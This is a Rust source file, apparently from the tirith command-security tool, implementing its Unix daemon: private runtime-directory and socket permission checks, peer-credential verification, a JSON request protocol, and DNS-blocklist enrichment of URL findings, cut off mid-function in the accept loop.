use serde::{Deserialize, Serialize};
use std::path::PathBuf;

#[cfg(unix)]
use std::io::Read as _;
#[cfg(unix)]
use std::time::Instant;
#[cfg(unix)]
use tokio::io::AsyncReadExt as _;

use tirith_core::verdict::{Action, Finding};

#[cfg(unix)]
use tirith_core::engine::{self, AnalysisContext};
#[cfg(unix)]
use tirith_core::extract::ScanContext;
#[cfg(unix)]
use tirith_core::network;
#[cfg(unix)]
use tirith_core::threatdb_api::{RuntimeThreatMode, RuntimeThreatNetwork};
#[cfg(unix)]
use tirith_core::tokenize::ShellType;
#[cfg(unix)]
use tirith_core::verdict::{Evidence, RuleId, Severity};

/// Directory that holds the daemon's runtime files (socket + PID).
///
/// Resolution order (first that yields a path wins):
///   1. `state_dir()` (`$XDG_STATE_HOME/tirith` or `~/.local/state/tirith`).
///   2. `$XDG_RUNTIME_DIR/tirith` — already a per-user, `0700`, OS-managed dir.
///   3. `/run/user/<euid>/tirith`, but only when `/run/user/<euid>` exists and is
///      owned by the euid (the standard systemd per-user runtime dir).
///   4. Last resort: a *per-uid* `/tmp/tirith-<uid>` directory.
///
/// The earlier options are per-user runtime dirs that are already `0700`; the
/// `/tmp` fallback shares the world-writable, sticky tempdir, so the bare
/// `/tmp/daemon.sock` path used to let any same-host user pre-bind the socket and
/// feed the hook path forged verdicts (F19). A uid-scoped subdir keeps the path
/// predictable for both client and server while denying other users write access.
///
/// Whatever dir is chosen, `ensure_private_dir` is the gate that actually makes
/// it safe to bind inside: it materializes the dir at `0700`, then STATs it and
/// refuses (fail-closed) if it is a symlink, not owned by the euid, or not exactly
/// `0700`. A deterministic `/tmp` path another user pre-created is therefore
/// rejected rather than reused or chmod-coerced.
#[cfg(unix)]
fn runtime_dir() -> PathBuf {
    runtime_dir_with_state(tirith_core::policy::state_dir())
}

#[cfg(unix)]
fn runtime_dir_with_state(state_dir: Option<PathBuf>) -> PathBuf {
    if let Some(state) = state_dir {
        return state;
    }

    let euid = unsafe { libc::geteuid() };

    // `$XDG_RUNTIME_DIR` is a per-user 0700 dir on most modern Linux desktops.
    // Treat empty as unset (matches shell `${VAR:-fallback}` semantics). Only use
    // it when the BASE is a real dir we own that is not group/other-writable —
    // otherwise another user could swap the leaf dir or socket from the parent.
    if let Ok(rt) = std::env::var("XDG_RUNTIME_DIR") {
        let trimmed = rt.trim();
        if !trimmed.is_empty() {
            let base = PathBuf::from(trimmed);
            if dir_owned_by_euid(&base, euid) {
                return base.join("tirith");
            }
        }
    }

    // `/run/user/<euid>` is the systemd-managed per-user runtime dir. Only use it
    // when it already exists AND is a safe per-user base (owned, not group/other-
    // writable) — otherwise fall through to the uid-scoped tempdir.
    // `ensure_private_dir` re-verifies the `tirith` subdir.
    let run_user = PathBuf::from(format!("/run/user/{euid}"));
    if dir_owned_by_euid(&run_user, euid) {
        return run_user.join("tirith");
    }

    std::env::temp_dir().join(format!("tirith-{euid}"))
}

/// `true` when `path` is a real directory (not a symlink), owned by `euid`, and
/// NOT writable by group or other. Used to decide whether a per-user runtime base
/// (`$XDG_RUNTIME_DIR`, `/run/user/<euid>`) is safe to bind under: a group/other-
/// writable base would let another local user remove or replace the leaf dir or
/// the socket. `symlink_metadata` (lstat) so a symlinked entry pointing at a
/// victim dir is rejected rather than followed.
#[cfg(unix)]
fn dir_owned_by_euid(path: &std::path::Path, euid: u32) -> bool {
    use std::os::unix::fs::MetadataExt;
    match std::fs::symlink_metadata(path) {
        Ok(meta) => {
            meta.is_dir()
                && !meta.file_type().is_symlink()
                && meta.uid() == euid
                && (meta.mode() & 0o022) == 0
        }
        Err(_) => false,
    }
}

#[cfg(not(unix))]
fn runtime_dir() -> PathBuf {
    tirith_core::policy::state_dir().unwrap_or_else(|| PathBuf::from("/tmp").join("tirith"))
}

fn socket_path() -> PathBuf {
    runtime_dir().join("daemon.sock")
}

fn pid_path() -> PathBuf {
    runtime_dir().join("daemon.pid")
}

/// Create `dir` (and parents) with mode `0700`, then PROVE it is safe to bind
/// inside before returning. This is the gate that defeats a same-host squatter:
/// when `runtime_dir()` falls back to a deterministic path in the world-writable,
/// sticky tempdir (`/tmp/tirith-<uid>`), another local user can `mkdir` it first.
/// Re-asserting `0700` is not enough — an attacker-owned dir would let the daemon
/// bind its socket inside a directory it does not control. So after materializing
/// the dir we STAT it (`symlink_metadata`, lstat — never follow a symlinked dir)
/// and FAIL CLOSED unless ALL hold:
///   * it is a real directory, not a symlink, and
///   * it is owned by our effective uid, and
///   * its permission bits are exactly `0700` (no group/other access).
///
/// A pre-created attacker-owned or loosened/symlinked path is rejected (the daemon
/// refuses to start) rather than reused or chmod-coerced. Owner-by-us tightening
/// stays: a dir WE pre-created world-writable is pulled back to `0700` and then
/// passes the re-stat.
#[cfg(unix)]
fn ensure_private_dir(dir: &std::path::Path) -> std::io::Result<()> {
    use std::io::{Error, ErrorKind};
    use std::os::unix::fs::{DirBuilderExt, MetadataExt, PermissionsExt};

    // Create (then verify) as atomically as practical. `recursive(true)` is
    // idempotent if the path already exists; the stat gate below — not this
    // call — is what decides whether an extant entry is trustworthy.
    std::fs::DirBuilder::new()
        .mode(0o700)
        .recursive(true)
        .create(dir)?;

    let euid = unsafe { libc::geteuid() };

    // lstat first so a symlink the squatter dropped in our place is caught BEFORE
    // any `set_permissions` (which follows symlinks and would chmod the target).
    let meta = std::fs::symlink_metadata(dir)?;
    if meta.file_type().is_symlink() || !meta.is_dir() {
        return Err(Error::other(format!(
            "runtime dir {} is a symlink or not a directory; refusing to use it",
            dir.display()
        )));
    }
    if meta.uid() != euid {
        return Err(Error::new(
            ErrorKind::PermissionDenied,
            format!(
                "runtime dir {} is owned by uid {}, not {euid}; refusing to use a \
                 directory another user controls",
                dir.display(),
                meta.uid()
            ),
        ));
    }

    // We own it and it is a real dir: safe to tighten a pre-existing looser mode
    // (`recursive(true)` leaves an extant dir's mode untouched).
    if meta.mode() & 0o777 != 0o700 {
        std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700))?;
    }

    // Re-stat and require exactly 0700 (no group/other bits). Closes the window
    // between the chmod and now, and rejects any setuid/setgid/sticky variation
    // we did not intend.
    let meta = std::fs::symlink_metadata(dir)?;
    if meta.file_type().is_symlink() || !meta.is_dir() || meta.uid() != euid {
        return Err(Error::new(
            ErrorKind::PermissionDenied,
            format!(
                "runtime dir {} changed identity under us; refusing to use it",
                dir.display()
            ),
        ));
    }
    if meta.mode() & 0o777 != 0o700 {
        return Err(Error::new(
            ErrorKind::PermissionDenied,
            format!(
                "runtime dir {} is mode {:#o} after tightening, not 0700; refusing \
                 to bind inside a group/other-accessible directory",
                dir.display(),
                meta.mode() & 0o777
            ),
        ));
    }

    Ok(())
}

/// Restrict the bound socket to owner read/write only (`0600`), so no other user
/// can `connect()` to it even if they can reach the directory. Called right after
/// `UnixListener::bind`.
#[cfg(unix)]
fn set_socket_perms(sock: &std::path::Path) -> std::io::Result<()> {
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(sock, std::fs::Permissions::from_mode(0o600))
}

/// Return the effective uid of the process on the other end of `fd`, or `None`
/// if the kernel could not supply peer credentials (e.g. the fd is not a
/// connected `AF_UNIX` socket). Used to reject cross-user connections so a same-
/// host attacker cannot drive the daemon (which the hook path trusts).
///
/// Platform notes for integrators:
/// - Linux and Android: `getsockopt(SOL_SOCKET, SO_PEERCRED)` filling `libc::ucred`; read
///   `ucred.uid` (the peer's *effective* uid at `connect()` time).
/// - macOS/BSD: `getsockopt(SOL_LOCAL, LOCAL_PEERCRED)` filling `libc::xucred`;
///   read `xucred.cr_uid`. NOTE: `libc` (0.2.x) does NOT export `getpeereuid`,
///   so we use `LOCAL_PEERCRED`/`xucred` instead of the `getpeereuid(3)` the
///   task hint mentioned. Verify `cr_version == XUCRED_VERSION` before trusting.
#[cfg(any(target_os = "linux", target_os = "android"))]
fn peer_euid(fd: std::os::unix::io::RawFd) -> Option<u32> {
    let mut cred = std::mem::MaybeUninit::<libc::ucred>::zeroed();
    let mut len = std::mem::size_of::<libc::ucred>() as libc::socklen_t;
    let rc = unsafe {
        libc::getsockopt(
            fd,
            libc::SOL_SOCKET,
            libc::SO_PEERCRED,
            cred.as_mut_ptr() as *mut libc::c_void,
            &mut len,
        )
    };
    if rc != 0 || len as usize != std::mem::size_of::<libc::ucred>() {
        return None;
    }
    // SAFETY: getsockopt returned 0 and filled the full struct.
    Some(unsafe { cred.assume_init() }.uid)
}

#[cfg(any(
    target_os = "macos",
    target_os = "ios",
    target_os = "freebsd",
    target_os = "dragonfly",
))]
fn peer_euid(fd: std::os::unix::io::RawFd) -> Option<u32> {
    let mut cred = std::mem::MaybeUninit::<libc::xucred>::zeroed();
    let mut len = std::mem::size_of::<libc::xucred>() as libc::socklen_t;
    let rc = unsafe {
        libc::getsockopt(
            fd,
            libc::SOL_LOCAL,
            libc::LOCAL_PEERCRED,
            cred.as_mut_ptr() as *mut libc::c_void,
            &mut len,
        )
    };
    // The kernel may report a length shorter than the full struct (fewer
    // groups), so require only that it covered through `cr_uid` rather than an
    // exact match — an over-strict equality would spuriously reject legitimate
    // same-uid peers.
    let min_len = std::mem::offset_of!(libc::xucred, cr_uid) + std::mem::size_of::<libc::uid_t>();
    if rc != 0 || (len as usize) < min_len {
        return None;
    }
    // SAFETY: getsockopt returned 0 and filled at least through `cr_uid`. The
    // backing buffer was zero-initialized, so any unfilled trailing groups read
    // as 0 rather than uninitialized memory.
    let cred = unsafe { cred.assume_init() };
    if cred.cr_version != libc::XUCRED_VERSION {
        return None;
    }
    Some(cred.cr_uid)
}

/// Fallback for Unix platforms we don't have a peer-credential path for: fail
/// closed by returning `None` so the caller drops the connection.
#[cfg(all(
    unix,
    not(target_os = "linux"),
    not(target_os = "android"),
    not(target_os = "macos"),
    not(target_os = "ios"),
    not(target_os = "freebsd"),
    not(target_os = "dragonfly"),
))]
fn peer_euid(_fd: std::os::unix::io::RawFd) -> Option<u32> {
    None
}

// Legacy daemons reject unknown verbs before bypass or policy discovery.
// Their `check` can fetch remote policy even with `offline: true`.
#[cfg(unix)]
const OFFLINE_CHECK: &str = "check_offline";

/// Wire protocol: one DaemonRequest per newline-delimited JSON line.
#[derive(Debug, Serialize, Deserialize)]
pub struct DaemonRequest {
    pub command: String,
    pub input: String,
    #[serde(default = "default_context")]
    pub context: String,
    pub cwd: Option<String>,
    pub shell: Option<String>,
    #[serde(default)]
    pub interactive: bool,
    /// Client-side TIRITH=0 bypass request from the invoking env.
    #[serde(default)]
    pub bypass_requested: bool,
    /// Older clients send `check` with this flag; omitting it means online.
    /// `check_offline` requires offline policy and enrichment regardless of
    /// this field or the daemon's startup environment.
    #[serde(default)]
    pub offline: bool,
    /// Client-side decision: the invoking shell has a non-empty
    /// `PYTHONINSPECT`, so `python3 -c <literal>` pipe sinks may run piped
    /// stdin as code. Like `offline`, only the CALLER's environment matters;
    /// the daemon's own environment is never consulted. `#[serde(default)]`
    /// keeps old clients and servers compatible.
    #[serde(default)]
    pub python_inspect_inherited: bool,
    /// Client-side decision: the invoking shell has a non-empty `CDPATH`, so
    /// a `cd` to a bare directory name on the line (`cd infra`) may change to
    /// another directory than the one tirith would read a plan from. Like
    /// `python_inspect_inherited`, only the CALLER's environment matters. An
    /// older client sends no field (`None`), which counts as `CDPATH` set:
    /// the IaC plan gate then does not follow such a `cd` (fail closed). An
    /// old server ignores the field.
    #[serde(default)]
    pub cdpath_inherited: Option<bool>,
    /// Client-side decision: the interactive shell that runs the command
    /// treats a word-start `#` as a comment (`false` from `tirith check
    /// --no-interactive-comments`, see `AnalysisContext::interactive_comments`).
    /// An older client sends no field, which reads as `true`, today's reading.
    /// An old server ignores the field, so it answers without
    /// [`DaemonResponse::interactive_comments_read`] and the client then
    /// analyzes locally.
    #[serde(
        default = "default_interactive_comments",
        skip_serializing_if = "is_default_interactive_comments"
    )]
    pub interactive_comments: bool,
}

fn default_context() -> String {
    "exec".to_string()
}

fn default_interactive_comments() -> bool {
    true
}

fn is_default_interactive_comments(interactive_comments: &bool) -> bool {
    *interactive_comments
}

#[derive(Debug, Serialize, Deserialize)]
pub struct DaemonResponse {
    pub action: Action,
    pub findings: Vec<Finding>,
    pub exit_code: i32,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
    #[serde(default)]
    pub bypass_honored: bool,
    #[serde(default)]
    pub bypass_available: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub policy_path_used: Option<String>,
    #[serde(default)]
    pub timings_ms: tirith_core::verdict::Timings,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub urls_extracted_count: Option<usize>,
    #[serde(default)]
    pub tier_reached: u8,
    /// All findings AFTER enrichment but BEFORE paranoia filtering.
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub raw_findings: Option<Vec<Finding>>,
    /// Action AFTER enrichment but BEFORE paranoia.
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub raw_action: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub requires_approval: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub approval_timeout_secs: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub approval_fallback: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub approval_rule: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub approval_description: Option<String>,
    /// M11 ch2 — the manifest `allowed[]` entry this command matched, for the
    /// client's audit context. The daemon runs the full `engine::analyze`, so
    /// this is populated from the verdict.
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub manifest_allowed_match: Option<String>,
    /// The daemon analyzed the request with its `interactive_comments`
    /// reading. A daemon that predates the field never sets it, so a client
    /// that asked for `interactive_comments: false` falls back to local
    /// analysis rather than accept a verdict without that reading.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub interactive_comments_read: bool,
    /// The program version of the daemon, set when the answer is sent. A daemon
    /// up to 0.5.1 sends none.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub version: Option<String>,
}

#[cfg(unix)]
const VERSION: &str = env!("CARGO_PKG_VERSION");

/// Ends the name of a check request. A daemon of another version refuses the
/// unknown name before it analyzes or records anything. The local check would
/// otherwise count the same command a second time. Older clients send none.
#[cfg(unix)]
const FOR_THIS_VERSION: &str = concat!("@", env!("CARGO_PKG_VERSION"));

/// A daemon outlives an update and goes on deciding with the rules it was
/// built with, so only a daemon of this very version may answer.
#[cfg(unix)]
fn from_another_version(response: &DaemonResponse) -> Option<String> {
    match response.version.as_deref() {
        Some(VERSION) => None,
        Some(other) => Some(format!(
            "version {}",
            tirith_core::agent_origin::sanitize_caller_version(other)
        )),
        None => Some("an older version".to_string()),
    }
}

/// The last-resort socket folder is in `/tmp`, where another user may have made it
/// first. Only a daemon of the same user may decide about a command.
#[cfg(unix)]
fn is_own_daemon(stream: &std::os::unix::net::UnixStream) -> bool {
    use std::os::fd::AsRawFd as _;

    // SAFETY: geteuid has no preconditions.
    peer_euid(stream.as_raw_fd()) == Some(unsafe { libc::geteuid() })
}

/// Connect to the daemon and run a check; `None` if unavailable or from another
/// version (caller falls back to local analysis).
#[cfg(unix)]
pub fn try_daemon_check(
    input: &str,
    shell: &str,
    cwd: Option<&str>,
    interactive: bool,
    interactive_comments: bool,
    offline: bool,
) -> Option<DaemonResponse> {
    let sock = socket_path();
    if !sock.exists() {
        return None;
    }

    use std::io::{BufRead, BufReader, Write};
    use std::os::unix::net::UnixStream;
    use std::time::Duration;

    let mut stream = UnixStream::connect(&sock).ok()?;
    if !is_own_daemon(&stream) {
        return None;
    }
    stream.set_read_timeout(Some(Duration::from_secs(5))).ok()?;
    stream
        .set_write_timeout(Some(Duration::from_secs(2)))
        .ok()?;

    let bypass_requested = std::env::var("TIRITH")
        .ok()
        .map(|v| v == "0")
        .unwrap_or(false);

    let offline = offline || super::offline_env_active();
    let req = DaemonRequest {
        command: format!(
            "{}{FOR_THIS_VERSION}",
            if offline { OFFLINE_CHECK } else { "check" }
        ),
        input: input.to_string(),
        context: "exec".to_string(),
        cwd: cwd.map(|s| s.to_string()),
        shell: Some(shell.to_string()),
        interactive,
        bypass_requested,
        offline,
        python_inspect_inherited: tirith_core::engine::python_inspect_env_active(),
        cdpath_inherited: Some(tirith_core::engine::cdpath_env_active()),
        interactive_comments,
    };

    let mut payload = serde_json::to_string(&req).ok()?;
    payload.push('\n');

    stream.write_all(payload.as_bytes()).ok()?;
    stream.flush().ok()?;

    let reader = BufReader::new(stream);
    let mut line = String::new();
    reader.take(1024 * 1024).read_line(&mut line).ok()?;

    let response: DaemonResponse = serde_json::from_str(line.trim()).ok()?;
    if let Some(other) = from_another_version(&response) {
        eprintln!(
            "tirith: the daemon is from {other} — falling back to local analysis. \
             Run `tirith daemon stop`, then start it again."
        );
        return None;
    }
    if offline && response.error.is_some() {
        // Never retry as `check`: the caller will analyze under its offline scope.
        eprintln!("tirith: daemon rejected offline check — falling back to local analysis");
        return None;
    }
    Some(response)
}

#[cfg(not(unix))]
pub fn try_daemon_check(
    _input: &str,
    _shell: &str,
    _cwd: Option<&str>,
    _interactive: bool,
    _interactive_comments: bool,
    _offline: bool,
) -> Option<DaemonResponse> {
    None
}

#[cfg(unix)]
fn handle_request(mut req: DaemonRequest) -> DaemonResponse {
    let empty_resp = |error: Option<String>, code: i32| DaemonResponse {
        action: Action::Allow,
        findings: vec![],
        exit_code: code,
        error,
        bypass_honored: false,
        bypass_available: false,
        policy_path_used: None,
        timings_ms: Default::default(),
        urls_extracted_count: None,
        tier_reached: 0,
        raw_findings: None,
        raw_action: None,
        requires_approval: None,
        approval_timeout_secs: None,
        approval_fallback: None,
        approval_rule: None,
        approval_description: None,
        manifest_allowed_match: None,
        interactive_comments_read: false,
        version: None,
    };

    let command = req.command.as_str();
    match command.strip_suffix(FOR_THIS_VERSION).unwrap_or(command) {
        "ping" => return empty_resp(None, 0),
        "check" => {}
        OFFLINE_CHECK => req.offline = true,
        other => return empty_resp(Some(format!("unknown command: {other}")), 1),
    }

    // Install and restore on the blocking worker, before even the bypass
    // policy lookup. Enrichment uses the same normalized request decision.
    tirith_core::policy::with_check_offline(req.offline, || {
        handle_request_with_analysis(req, engine::analyze_returning_policy)
    })
}

#[cfg(unix)]
fn handle_request_with_analysis(
    req: DaemonRequest,
    analyze: impl FnOnce(
        &AnalysisContext,
    ) -> (tirith_core::verdict::Verdict, tirith_core::policy::Policy),
) -> DaemonResponse {
    let shell_type = req
        .shell
        .as_deref()
        .and_then(|s| s.parse::<ShellType>().ok())
        .unwrap_or(ShellType::Posix);

    let scan_ctx = match req.context.as_str() {
        "paste" => ScanContext::Paste,
        _ => ScanContext::Exec,
    };

    // Match the local engine fast-path: an honored bypass short-circuits at
    // tier 2 with no findings/URLs and zero timings.
    if req.bypass_requested {
        let policy = tirith_core::policy::Policy::discover(req.cwd.as_deref());
        let bypass_allowed = if req.interactive {
            policy.allow_bypass_env
        } else {
            policy.allow_bypass_env_noninteractive
        };
        if bypass_allowed {
            return DaemonResponse {
                action: Action::Allow,
                findings: vec![],
                exit_code: 0,
                error: None,
                bypass_honored: true,
                bypass_available: true,
                policy_path_used: policy.path,
                timings_ms: tirith_core::verdict::Timings {
                    tier0_ms: 0.0,
                    tier1_ms: 0.0,
                    tier2_ms: Some(0.0),
                    tier3_ms: None,
                    total_ms: 0.0,
                },
                urls_extracted_count: None,
                tier_reached: 2,
                raw_findings: None,
                raw_action: None,
                requires_approval: None,
                approval_timeout_secs: None,
                approval_fallback: None,
                approval_rule: None,
                approval_description: None,
                manifest_allowed_match: None,
                interactive_comments_read: true,
                version: None,
            };
        }
    }

    let ctx = AnalysisContext {
        input: req.input,
        shell: shell_type,
        scan_context: scan_ctx,
        raw_bytes: None,
        interactive: req.interactive,
        cwd: req.cwd,
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::Unread,
        python_inspect_inherited: req.python_inspect_inherited,
        // An older client does not say: treat its `CDPATH` as set.
        cdpath_inherited: req.cdpath_inherited.unwrap_or(true),
        interactive_comments: req.interactive_comments,
    };

    // Retain the engine's resolved policy, including remote policy and local
    // overlays. Rediscovery costs another read/fetch and can give enrichment a
    // different policy if configuration changes during the request.
    let (mut verdict, policy) = analyze(&ctx);

    // An honored bypass skipped analysis, so it skips every late lookup too
    // (#284).
    if !verdict.bypass_honored {
        let network = RuntimeThreatNetwork::from_offline(req.offline);
        let mut late_findings = tirith_core::threatdb_api::enrich_command_for_policy(
            &ctx.input,
            ctx.interactive_comments_reading().as_deref(),
            shell_type,
            &policy,
            RuntimeThreatMode::Daemon,
            network,
        );

        if let Some(late) = tirith_core::threatdb_api::LateLookups::after(
            &late_findings,
            &ctx.input,
            ctx.interactive_comments_reading().as_deref(),
            shell_type,
            &policy.threat_intel,
            network,
        ) {
            if let Some(mut child) = crate::cli::late_lookups::start(&late) {
                // The daemon lives on, so it has to collect the ended process.
                std::thread::spawn(move || child.wait());
            }
        }

        // Daemon-only: network-aware enrichment is too slow for the sync path.
        // Skipped entirely when the CALLER asked for offline analysis (repo-0373):
        // short-URL resolution is HTTP and the blocklist lookups are DNS, and the
        // daemon's own process env cannot see the invoking shell's TIRITH_OFFLINE,
        // so the decision arrives on the request. This mirrors the inline path's
        // explicit cache-only runtime-enrichment mode.
        if !req.offline {
            // Engine findings carry the shortened-URL rule that drives redirect
            // resolution. Runtime threat findings are a second input to the same
            // bounded DNS pass so their URL evidence retains the old coverage.
            let network_findings = enrich_with_network_checks(
                &mut verdict.findings,
                &late_findings,
                &tirith_core::extract::extract_urls(&ctx.input, shell_type),
            );
            late_findings.extend(network_findings);
        }

        // All post-engine producers meet policy at one final merge point. In
        // particular, severity_overrides for AnalysisIncomplete now apply equally
        // to daemon runtime and network enrichment.
        tirith_core::escalation::merge_late_findings(&mut verdict, late_findings, &policy);
    }

    // Snapshot after enrichment, before paranoia filtering (ADR-13).
    let raw_findings = Some(verdict.findings.clone());
    let raw_action_str = Some(format!("{:?}", verdict.action));

    engine::filter_findings_by_paranoia(&mut verdict, policy.paranoia);

    // Capture before `verdict.findings` is moved below.
    let manifest_allowed_match = verdict.manifest_allowed_match.clone();
    let requires_approval = verdict.requires_approval;
    let approval_timeout_secs = verdict.approval_timeout_secs;
    let approval_fallback = verdict.approval_fallback.clone();
    let approval_rule = verdict.approval_rule.clone();
    let approval_description = verdict.approval_description.clone();

    DaemonResponse {
        action: verdict.action,
        findings: verdict.findings,
        exit_code: verdict.action.exit_code(),
        error: None,
        bypass_honored: verdict.bypass_honored,
        bypass_available: verdict.bypass_available,
        policy_path_used: verdict.policy_path_used,
        timings_ms: verdict.timings_ms,
        urls_extracted_count: verdict.urls_extracted_count,
        tier_reached: verdict.tier_reached,
        raw_findings,
        raw_action: raw_action_str,
        requires_approval,
        approval_timeout_secs,
        approval_fallback,
        approval_rule,
        approval_description,
        manifest_allowed_match,
        interactive_comments_read: true,
        version: None,
    }
}

/// Run network checks on URL-referencing findings (daemon path only, where
/// latency is acceptable).
#[cfg(unix)]
fn enrich_with_network_checks(
    engine_findings: &mut [Finding],
    late_findings: &[Finding],
    urls: &[tirith_core::extract::ExtractedUrl],
) -> Vec<Finding> {
    let mut new_findings = Vec::new();
    // One cancellable resolver and one absolute budget cover every host in this
    // daemon request. Distinct attacker-controlled findings cannot each reset
    // the DNS deadline/query allowance.
    let mut dns = network::SystemDnsResolver::new()
        .ok()
        .map(|resolver| (resolver, network::DnsRequestBudget::dnsbl()));

    // Resolve shortened URLs and surface blocklist hits on destinations.
    for finding in engine_findings.iter_mut() {
        if finding.rule_id != RuleId::ShortenedUrl {
            continue;
        }

        let url = finding.evidence.iter().find_map(|e| match e {
            Evidence::Url { raw } => Some(raw.clone()),
            _ => None,
        });

        if let Some(url) = url {
            if let Some(resolved) = network::resolve_shortened_url(&url) {
                finding.description =
                    format!("{} — resolves to: {}", finding.description, resolved);

                // DNS blocklist on the resolved destination's host.
                if let Some(host) = extract_host_from_url(&resolved) {
                    let blocklist_hits = dns
                        .as_mut()
                        .map(|(resolver, budget)| {
                            network::check_dns_blocklist_with(&host, resolver, budget)
                        })
                        .unwrap_or_default();
                    if !blocklist_hits.is_empty() {
                        new_findings.push(Finding {
                            rule_id: RuleId::ShortenedUrl,
                            severity: Severity::High,
                            title: "Shortened URL destination on DNS blocklist".to_string(),
                            description: format!(
                                "Resolved destination '{}' appears on: {}",
                                resolved,
                                blocklist_hits.join(", ")
                            ),
                            evidence: vec![Evidence::Url { raw: resolved }],
                            human_view: None,
                            agent_view: None,
                            mitre_id: None,
                            custom_rule_id: None,
                        });
                    }
                }
            }
        }
    }

    // DNS blocklist on every URL host in any finding.
    let mut checked_hosts = std::collections::HashSet::new();
    for finding in engine_findings.iter().chain(late_findings.iter()) {
        for evidence in &finding.evidence {
            if let Evidence::Url { raw } = evidence {
                // Original command evidence uses its actual client authority.
                // Unassociated enrichment URLs retain generic URL semantics;
                // a redirect URL is owned by the resolver's HTTP client.
                for host in tirith_core::session_warnings::extract_domains_from_evidence_with_urls(
                    std::slice::from_ref(evidence),
                    urls,
                ) {
                    if checked_hosts.insert(host.clone()) {
                        let hits = dns
                            .as_mut()
                            .map(|(resolver, budget)| {
                                network::check_dns_blocklist_with(&host, resolver, budget)
                            })
                            .unwrap_or_default();
                        if !hits.is_empty() {
                            new_findings.push(Finding {
                                rule_id: finding.rule_id,
                                severity: Severity::High,
                                title: "URL host on DNS blocklist".to_string(),
                                description: format!(
                                    "Host '{}' appears on: {}",
                                    host,
                                    hits.join(", ")
                                ),
                                evidence: vec![Evidence::Url { raw: raw.clone() }],
                                human_view: None,
                                agent_view: None,
                                mitre_id: None,
                                custom_rule_id: None,
                            });
                        }
                    }
                }
            }
        }
    }

    new_findings
}

/// Extract the host portion from a URL string.
fn extract_host_from_url(url: &str) -> Option<String> {
    let after_scheme = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .or_else(|| url.strip_prefix("//"))?;

    let end = after_scheme
        .find(['/', '?', '#', ':'])
        .unwrap_or(after_scheme.len());

    let host = &after_scheme[..end];
    if host.is_empty() {
        None
    } else {
        Some(host.to_lowercase())
    }
}

#[cfg(unix)]
fn run_server(sock: &std::path::Path, pid: &std::path::Path) -> i32 {
    if let Some(parent) = sock.parent() {
        // 0700, owned-by-us, non-symlink so no other user can drop a same-named
        // socket beside ours, read the directory, or pre-squat the path (F19).
        // Refuse to start if `ensure_private_dir` can't prove all of that.
        if let Err(e) = ensure_private_dir(parent) {
            eprintln!(
                "tirith: refusing to start — runtime dir {} is not a private \
                 owner-only directory: {e}",
                parent.display()
            );
            return 1;
        }
    }

    // Clean up a stale socket from a previous unclean shutdown.
    let _ = std::fs::remove_file(sock);

    if let Err(e) = std::fs::write(pid, std::process::id().to_string()) {
        eprintln!("tirith: failed to write PID file: {e}");
        return 1;
    }

    let rt = match tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
    {
        Ok(rt) => rt,
        Err(e) => {
            eprintln!("tirith: failed to create tokio runtime: {e}");
            return 1;
        }
    };

    let exit = rt.block_on(async {
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
        use tokio::net::UnixListener;

        let listener = match UnixListener::bind(sock) {
            Ok(l) => l,
            Err(e) => {
                eprintln!("tirith: failed to bind socket {}: {e}", sock.display());
                return 1;
            }
        };

        // Restrict the socket to owner-only (0600) immediately after bind so no
        // other user can connect (F19). Bail if we can't, rather than serve an
        // over-permissive socket.
        if let Err(e) = set_socket_perms(sock) {
            eprintln!(
                "tirith: failed to set 0600 perms on socket {}: {e}",
                sock.display()
            );
            return 1;
        }

        eprintln!(
            "tirith: daemon listening on {} (PID {})",
            sock.display(),
            std::process::id()
        );

        let shutdown = async {
            #[cfg(unix)]
            {
                let mut sigterm =
                    tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())
                        .expect("failed to install SIGTERM handler");
                let mut sigint =
                    tokio::signal::unix::signal(tokio::signal::unix::SignalKind::interrupt())
                        .expect("failed to install SIGINT handler");
                tokio::select! {
                    _ = sigterm.recv() => {},
                    _ = sigint.recv() => {},
                }
            }
            #[cfg(not(unix))]
            {
                tokio::signal::ctrl_c().await.ok();
            }
        };

        tokio::pin!(shutdown);

        // Periodic threat DB update: own timer, coordinating with concurrent
        // `tirith check` processes via the same lockfile + next-check-at state.
        let threatdb_update_handle = tokio::spawn(async {
            // Initial delay so the daemon stabilizes first.
            tokio::time::sleep(tokio::time::Duration::from_secs(60)).await;
            loop {
                // spawn_blocking — the check does filesystem I/O.
                let should_spawn =
                    tokio::task::spawn_blocking(daemon_should_spawn_update)
                        .await
                        .unwrap_or(false);

                if should_spawn {
                    // Detached child so the daemon doesn't block on the download.
                    let _ = tokio::task::spawn_blocking(|| {
                        if let Ok(exe) = std::env::current_exe() {
                            let _ = std::process::Command::new(exe)
                                .args(["threat-db", "update", "--background"])
                                .stdin(std::process::Stdio::null())
                                .stdout(std::process::Stdio::null())
                                .stderr(std::process::Stdio::null())
                                .spawn();
                        }
                    })
                    .await;
                }

                tokio::time::sleep(tokio::time::Duration::from_secs(15 * 60)).await;
            }
        });

        loop {
            tokio::select! {
                _ = &mut shutdown => {
                    threatdb_update_handle.abort();
                    eprintln!("tirith: daemon shutting down");
                    break;
                }
                result = listener.accept() => {
                    match result {
                        Ok((stream, _addr)) => {
                            tokio::spawn(async move {
                                // Reject cross-user peers: the hook path trusts
                                // the daemon's verdict, so only the owning uid may
                                // connect (F19). Drop silently on mismatch or when
                                // peer creds are unavailable (fail closed).
                                {
                                    use std::os::unix::io::AsRawFd;
